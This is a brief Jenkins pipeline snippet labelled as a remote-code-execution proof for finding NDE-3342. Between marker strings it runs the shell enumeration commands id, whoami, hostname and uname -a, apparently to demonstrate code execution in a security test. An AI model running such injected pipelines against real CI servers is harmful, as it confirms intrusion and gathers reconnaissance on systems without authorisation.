// NDE-3342 RCE PROOF -- harmless enumeration only
node {
    sh '''
      echo "NASJON_RCE_MARKER_3342_START"
      id; whoami; hostname; uname -a
      echo "NASJON_RCE_MARKER_3342_END"
    '''
}
